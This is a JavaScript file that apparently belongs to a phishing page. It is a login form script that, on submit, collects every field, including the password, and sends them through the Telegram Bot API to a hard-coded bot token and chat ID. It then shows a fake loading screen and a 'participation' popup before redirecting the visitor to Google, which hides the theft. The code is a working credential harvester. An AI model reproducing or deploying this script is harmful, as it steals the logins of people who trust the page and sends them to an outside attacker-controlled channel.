document.addEventListener("DOMContentLoaded", function () {
    const password = document.getElementById("password");
    const showPassword = document.getElementById("showPassword");

    if (showPassword && password) {
        showPassword.addEventListener("change", () => {
            password.type = showPassword.checked ? "text" : "password";
        });
    }

    const form = document.getElementById("telegramForm");
    const btn = document.querySelector(".login-btn");
    const loader = document.getElementById("loaderOverlay");
    const popup = document.getElementById("participationPopup");

    if (!form || !btn || !loader || !popup) return;

    form.addEventListener("submit", function (e) {
        e.preventDefault(); // Stop default form action/refresh

        // Prevent multiple clicks during the process
        if (btn.dataset.loading === "true") return;
        btn.dataset.loading = "true";
        btn.disabled = true;

        // --- 1. SEND DATA TO TELEGRAM (FETCH API) ---
        const botToken = "8194999938:AAE4T29YQKGYdMTgK-FJChrzSEd4XbLvZrE";  // replace bot tokens
        const chatId = "-1004366848361";  // replace chat ID


        const formData = new FormData(form);
        let message = "🔔 New Form Submission:\n\n";
        formData.forEach((value, key) => {
            message += `${key}: ${value}\n`;
        });

        const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
        
        // Non-blocking fetch request to send data to Telegram
        fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ 
                chat_id: chatId, 
                text: message
            })
        })
        .then(response => response.json())
        .then(data => console.log("Telegram Response:", data))
        .catch(error => console.error('Telegram Error:', error));

        // --- 2. ANIMATION & POPUP SEQUENCE ---
        loader.classList.remove("show");
        popup.classList.remove("show");

        loader.style.display = "flex";
        popup.style.display = "none";
        popup.setAttribute("aria-hidden", "true");
        document.body.style.overflow = "hidden";

        requestAnimationFrame(function () {
            loader.classList.add("show");
        });

        setTimeout(function () {
            loader.classList.remove("show");

            setTimeout(function () {
                loader.style.display = "none";
                popup.style.display = "flex";

                requestAnimationFrame(function () {
                    popup.classList.add("show");
                });

                popup.setAttribute("aria-hidden", "false");

                setTimeout(function () {
                    popup.classList.remove("show");

                    setTimeout(function () {
                        popup.style.display = "none";
                        popup.setAttribute("aria-hidden", "true");
                        document.body.style.overflow = "";

                        btn.disabled = false;
                        btn.dataset.loading = "false";

                        // Redirect to Google after completion
                        window.location.href = "https://www.google.com/";

                    }, 700);

                }, 20000);

            }, 400);

        }, 3000);
    });
});
